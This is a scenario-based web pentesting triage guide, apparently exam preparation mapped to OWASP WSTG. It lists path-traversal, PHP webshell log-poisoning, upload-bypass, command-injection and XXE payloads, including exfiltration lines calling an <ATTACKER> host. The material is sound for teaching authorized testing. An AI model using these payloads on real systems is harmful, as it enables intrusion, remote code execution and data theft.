# Phase 4 — File & Resource Attacks: Scenario Triage Guide

**Format 3 of 3 — observation-first, not technique-first.** Don't start from "which technique should I run" — start from what the scenario says or what you already see on screen, find the matching entry below, and act. Entries are not in a fixed order; jump straight to the one that matches. Authorized targets only.

Scope per `ine-to-wstg.md`: `WSTG-ATHZ-01`, `WSTG-INPV-07`, `WSTG-INPV-11`, `WSTG-INPV-12`, `WSTG-CONF-03`, `WSTG-CONF-04`, `WSTG-CONF-09`, `WSTG-BUSL-08`, `WSTG-BUSL-09`. (`WSTG-CONF-11`, subdomain takeover, is sometimes mapped here too — it isn't a file/resource technique, handle it in recon instead.)

---

### "The question gives me a parameter that loads/downloads/includes something"

Test traversal first:

```text
../../../etc/passwd              Linux
..\..\..\windows\win.ini         Windows
```

Real file content in the response = confirmed (`WSTG-ATHZ-01`). If blocked, try before giving up:

```text
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd     encoded
%252e%252e%252f...                          double-encoded (bypasses pre-decode filtering)
....//....//....//etc/passwd                non-recursive strip bypass
```

→ Next: "I can read files, now I need a shell" or "I just need to read a file", below.

---

### "I just need to read a specific file's contents"

If the backend is PHP, don't settle for the rendered/executed output — pull the raw source instead:

```text
<PARAM>=php://filter/convert.base64-encode/resource=<FILE>
```
`base64 -d` the response. This answers "what's in this config/source file" questions directly — no further escalation needed.

---

### "I can read files, now the question wants command execution / a shell"

Confirm the backend is PHP first (error text, `.php` URLs, `X-Powered-By`). Then poison something the server logs or stores and include it through the already-confirmed traversal:

```text
User-Agent: <?php system($_GET['cmd']); ?>
<PARAM>=../../../../../../var/log/apache2/access.log&cmd=id
```

Log path not reachable? Try the session file (set any session-stored value to the same payload first):

```text
<PARAM>=../../../../../../var/lib/php/sessions/sess_<PHPSESSID>&cmd=id
```

Both fail, and the box looks old/misconfigured? Only then try a remote wrapper — it needs `allow_url_include=On`, off by default since PHP 5.2:

```text
<PARAM>=php://input                 POST body executes
<PARAM>=http://<ATTACKER>/shell.txt
```

---

### "There's an upload form (avatar, document, import) in scope"

```text
1. Upload a real file. Find the stored path, request it directly.
2. Upload a minimal shell under the same extension. Request it with ?cmd=id.
```

Real command output = done (`WSTG-BUSL-08`/`WSTG-BUSL-09`). → If it's stored but doesn't execute, go to the next entry.

---

### "My upload is stored but served as a plain/static file, not executed"

The directory blocks execution, not the file itself. Bypass in this order, cheapest first:

```text
Content-Type: application/x-php  →  image/jpeg
shell.php.jpg / shell.pHp / shell.phtml / shell.php5 / shell.phar
```

```text
filename="../../../../var/www/html/shell.php"        escape the blocked directory
```

```apacheconf
AddType application/x-httpd-php .jpg                  .htaccess override, Apache only
```

```bash
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg    magic-byte/content inspection active
```

---

### "There's a feature that obviously calls an OS tool" (ping, convert, extract, report)

```text
; id | id || id && id `id` $(id)
```

Output renders in the response = confirmed (`WSTG-INPV-12`). → If nothing changes, go to the next entry.

---

### "The command separator changes nothing visible"

Confirm blind with a deliberate delay before concluding there's no injection:

```text
; ping -c 10 127.0.0.1     Linux
& ping -n 10 127.0.0.1     Windows
```

Confirmed, but the question needs an actual value, not yes/no:

```text
; whoami > /var/www/static/out.txt                redirect to a reachable path
; curl http://<ATTACKER>/$(whoami)                 OOB, same subnet only — no internet on exam day
```

---

### "The feature looks like it evaluates/calculates something, not an OS command"

That's `WSTG-INPV-11` (code injection), a different sink from the shell — a separator does nothing here. Use a language-native payload instead:

```text
;phpinfo();                                PHP eval sink
__import__('os').system('id')              Python eval sink
require('child_process').execSync('id')    Node vm sink
```

---

### "The endpoint takes raw XML, SOAP, or I can upload an SVG/office document"

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<data>&xxe;</data>
```

Value reflects, or an error names the file = confirmed (`WSTG-INPV-07`). → If it's SSRF the question wants, replace the `SYSTEM` target with an internal URL instead of a file path.

---

### "My XML payload gets no reaction at all"

Only a single value is attacker-controlled, not the whole document — try XInclude:

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

Still nothing — go fully blind/OOB. Host a DTD on a listener on your own subnet (Kali has no internet on exam day, never rely on a public collaborator service):

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<ATTACKER>/?x=%file;'>">
%eval; %exfil;
```
```xml
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://<ATTACKER>/evil.dtd"> %xxe; ]>
```

Only an uploaded SVG/DOCX is reachable, no raw XML body? Put the same entities there instead (DOCX/XLSX/PPTX are zip archives — edit the inner `.xml`, re-zip).

---

### "The question asks about an exposed backup, config, or leftover file" (no injection implied)

No payload needed, this is enumeration (`WSTG-CONF-04`):

```bash
ffuf -u "http://<VHOST>/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/raft-small-extensions.txt -mc 200
```

Check by hand too: `.git/`, `.env`, `config.php.bak`, `web.config.bak`, `wp-config.php~`. Found something outside the web root? Read it through the traversal entry above.

---

### "The question asks which file extensions actually run as code"

That's `WSTG-CONF-03`: request a known script extension directly and compare — executed output vs. plain/downloaded content. Reuse this fact for any upload bypass you're also working on.

---

### "The question asks if a file/directory is world-readable or writable"

That's `WSTG-CONF-09` — a consequence of access you already have, not a separate attack. Check: directory listing on? Upload folder writable from outside? Backup readable with no auth? Record it as the finding's impact.

---

### "I see a `phar://` wrapper or a serialized blob (`O:8:"stdClass"`, `rO0AB...`) somewhere"

Only then, test deserialization — never as a default sweep:

```text
<PARAM>=phar://<UPLOADED_ARCHIVE>/internal_file.php
```

---

### "Nothing I try changes the response at all"

Before concluding the entry point is safe: confirm the OS (try the other one's path separator once), confirm you're not hitting a filter (`403`, rewritten request → Phase 8's encoding bypass), and confirm the entry point actually reaches the backend you think it does. Then move to the next entry point — a target that resists every entry above is not the one the question is about.

---

### "A tool (ffuf/commix) found nothing, or the VM is slow"

Re-confirm the manual payload first — a tool miss never overrides a manual finding. Run one tool at a time, scoped to an already-confirmed parameter, not a blind sweep of the whole app.
